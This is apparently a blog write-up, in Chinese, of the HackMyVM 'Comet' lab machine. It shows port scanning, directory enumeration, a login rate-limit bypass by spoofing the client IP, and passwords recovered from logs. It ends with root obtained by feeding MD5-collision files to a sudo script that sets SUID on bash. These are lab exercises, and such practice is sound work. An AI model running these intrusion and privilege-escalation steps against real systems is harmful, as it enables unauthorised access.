---
date: 2025-04-24T22:12:27+08:00
title : 'HackMyVM-Comet'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
[10:13:49] dingtom@192.168.31.187:~ $ rustscan -a 192.168.31.60 -r 1-65535 --scripts default
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/home/dingtom/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open 192.168.31.60:22
Open 192.168.31.60:80
[~] Starting Script(s)
[~] Starting Nmap 7.95 ( https://nmap.org ) at 2025-04-24 10:14 EDT
Initiating ARP Ping Scan at 10:14
Scanning 192.168.31.60 [1 port]
Completed ARP Ping Scan at 10:14, 0.05s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 10:14
Completed Parallel DNS resolution of 1 host. at 10:14, 0.01s elapsed
DNS resolution of 1 IPs took 0.01s. Mode: Async [#: 1, OK: 1, NX: 0, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 10:14
Scanning comet (192.168.31.60) [2 ports]
Discovered open port 22/tcp on 192.168.31.60
Discovered open port 80/tcp on 192.168.31.60
Completed SYN Stealth Scan at 10:14, 0.03s elapsed (2 total ports)
Nmap scan report for comet (192.168.31.60)
Host is up, received arp-response (0.00067s latency).
Scanned at 2025-04-24 10:14:33 EDT for 0s

PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 64
80/tcp open  http    syn-ack ttl 64
MAC Address: 08:00:27:25:AA:03 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)

Read data files from: /usr/share/nmap
Nmap done: 1 IP address (1 host up) scanned in 0.21 seconds
           Raw packets sent: 3 (116B) | Rcvd: 3 (116B)


[10:16:39] dingtom@192.168.31.187:~/workspace $ gobuster dir -u http://192.168.31.60/ \
-w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt \
--random-agent  -x php,html,zip,txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.31.60/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              Mozilla/5.0 (Macintosh; U; Intel Mac OS X 10_6_3; ko-kr) AppleWebKit/533.16 (KHTML, like Gecko) Version/5.0 Safari/533.16
[+] Extensions:              php,html,zip,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 315] [--> http://192.168.31.60/images/]
/index.html           (Status: 200) [Size: 7097]
/.html                (Status: 403) [Size: 278]
/.php                 (Status: 403) [Size: 278]
/contact.html         (Status: 200) [Size: 5886]
/about.html           (Status: 200) [Size: 7024]
/blog.html            (Status: 200) [Size: 8242]
/login.php            (Status: 200) [Size: 1443]
/support.html         (Status: 200) [Size: 6329]
/ip.txt               (Status: 200) [Size: 0]
/js                   (Status: 301) [Size: 311] [--> http://192.168.31.60/js/]
/.php                 (Status: 403) [Size: 278]
/.html                (Status: 403) [Size: 278]
/server-status        (Status: 403) [Size: 278]
```

发现登录入口

这个地方发现一个神奇的问题

在输错一次密码之后会无法登录

发现有 /ip.txt 路径

```text
[10:14:56] dingtom@192.168.31.187:~ $ curl 'http://192.168.31.60/ip.txt'
192.168.31.15
```

会一直加载不出来

```text
[10:47:22] dingtom@192.168.31.187:~ $ curl 'http://192.168.31.60/ip.txt' 2>/dev/null| wc -c
0
```

可以登录了，这里使用 burp 的 fakeip 插件尝试绕过

```text
[10:47:48] dingtom@192.168.31.187:~ $ curl 'http://192.168.31.60/ip.txt'
61.233.223.156
```

还可以继续发送，说明配置有问题

```text
admin:solitario
```

登录之后有很多 log 日志文件

```text
[0:11:36] dingtom@192.168.31.187:~/workspace $ wget http://192.168.31.60/logFire/firewall_update


prettywoman

[0:18:33] dingtom@192.168.31.187:~/workspace $ wget -r -np http://192.168.31.60/logFire/
[0:20:55] dingtom@192.168.31.187:~/workspace/192.168.31.60/logFire $ rm firewall_update
[0:23:49] dingtom@192.168.31.187:~/workspace/192.168.31.60/logFire $ cat * | grep -v 'td valign=' | grep -v 'Port scan' | grep -v 'Connection refused' | grep -v 'Dropped packet' | grep -v 'unauthorized URL' | grep -v 'Intrusion attempt'

2023-02-19 16:35:31 192.168.1.10 | 192.168.1.50 | Allowed | Inbound connection | Joe
...
```

ssh 没有大写的用户!

```text
joe:prettywoman

[5:19:16] dingtom@192.168.31.187:~ $ pwncat-cs joe@192.168.31.60
[05:19:31] Welcome to pwncat 🐈!                                                                                                               __main__.py:164
Password: ***********
[05:20:11] 192.168.31.60:22: normalizing shell path                                                                                             manager.py:957
           192.168.31.60:22: registered new host w/ db                                                                                          manager.py:957
(local) pwncat$
(remote) joe@comet.hmv:/home/joe$ id
uid=1000(joe) gid=1000(joe) groups=1000(joe)

(remote) joe@comet.hmv:/home/joe$ cat user.txt
cc32dbc17ec3ddf89f9e6d0991c82616

(remote) joe@comet.hmv:/home/joe$ sudo -l
Matching Defaults entries for joe on comet:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User joe may run the following commands on comet:
    (ALL : ALL) NOPASSWD: /bin/bash /home/joe/coll
(remote) joe@comet.hmv:/home/joe$ ls -la
total 32
drwxr-xr-x 3 joe  joe  4096 Feb 19  2023 .
drwxr-xr-x 3 root root 4096 Feb 19  2023 ..
lrwxrwxrwx 1 root root    9 Feb 25  2023 .bash_history -> /dev/null
-rw-r--r-- 1 joe  joe   220 Feb 19  2023 .bash_logout
-rw-r--r-- 1 joe  joe  3526 Feb 19  2023 .bashrc
-rwxr-xr-x 1 root root  366 Feb 19  2023 coll
drwxr-xr-x 3 joe  joe  4096 Feb 19  2023 .local
-rw-r--r-- 1 joe  joe   807 Feb 19  2023 .profile
-rwx------ 1 joe  joe    33 Feb 19  2023 user.txt

(remote) joe@comet.hmv:/home/joe$ cat coll
#!/bin/bash
exec 2>/dev/null

file1=/home/joe/file1
file2=/home/joe/file2
md5_1=$(md5sum $file1 | awk '{print $1}')
md5_2=$(md5sum $file2 | awk '{print $1}')


if      [[ $(head -n 1 $file1) == "HMV" ]] &&
        [[ $(head -n 1 $file2) == "HMV" ]] &&
        [[ $md5_1 == $md5_2 ]] &&
        [[ $(diff -q $file1 $file2) ]]; then
    chmod +s /bin/bash
    exit 0
else
    exit 1
fi

[5:30:20] dingtom@192.168.31.187:~/tools/misc $ git clone git@github.com:zhijieshi/md5collgen.git
[5:31:37] dingtom@192.168.31.187:md5collgen git:(master) $ echo 'HMV' > key
[5:32:33] dingtom@192.168.31.187:md5collgen git:(master*) $ ./md5collgen key -o file1 file2
(local) pwncat$ upload tools/misc/md5collgen/file1
(local) pwncat$ upload tools/misc/md5collgen/file2

(remote) joe@comet.hmv:/home/joe$ sudo /bin/bash /home/joe/coll
(remote) joe@comet.hmv:/home/joe$ ls -la /bin/bash
-rwsr-sr-x 1 root root 1234376 Mar 27  2022 /bin/bash
(remote) joe@comet.hmv:/home/joe$ bash -p
(remote) root@comet.hmv:/home/joe# cd /root/
(remote) root@comet.hmv:/root# cat root.txt
052cf26a6e7e33790391c0d869e2e40c
```
